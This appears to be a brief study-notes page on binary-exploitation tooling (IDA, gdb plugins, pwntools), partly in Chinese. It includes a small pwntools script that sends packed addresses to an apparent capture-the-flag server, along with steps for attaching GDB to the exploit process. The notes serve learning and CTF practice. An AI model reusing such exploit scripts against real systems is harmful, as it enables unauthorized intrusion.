## pestudio

## IDA
- IDA Pro
## [gdb](https://github.com/ianchen0119/AwesomeCS/wiki/3-2-GNU-Debugger)
- gdb-peda
- .gdbinit
- gef

## [pwntools](https://github.com/Gallopsled/pwntools)

![](https://i.imgur.com/hjkb944.png)

```python=
from pwn import *
  2 context(arch = 'i386', os = 'linux')
  3 r = remote('quiz.ais3.org', 10102)
  4 s = r.recvuntil(':')
  5 print(s)
  6 r.sendline(p32(0x4210728)) # 將 16 進制轉換成 32 bits 的字串
  7 s = r.recvuntil(':')
  8 print(s)
  9 r.sendline(p32(0x4210824)) # 將 16 進制轉換成 32 bits 的字串
 10 r.interactive()
```
### 連上 GDB
1. 在 exploit.py 加上 `raw_input()` 並執行
2. 這時候我們會拿到目標的 Process I'd
3. 拿到 pid 以後，打開 GDB 並輸入:
```shell=
attach your_pid_number
```
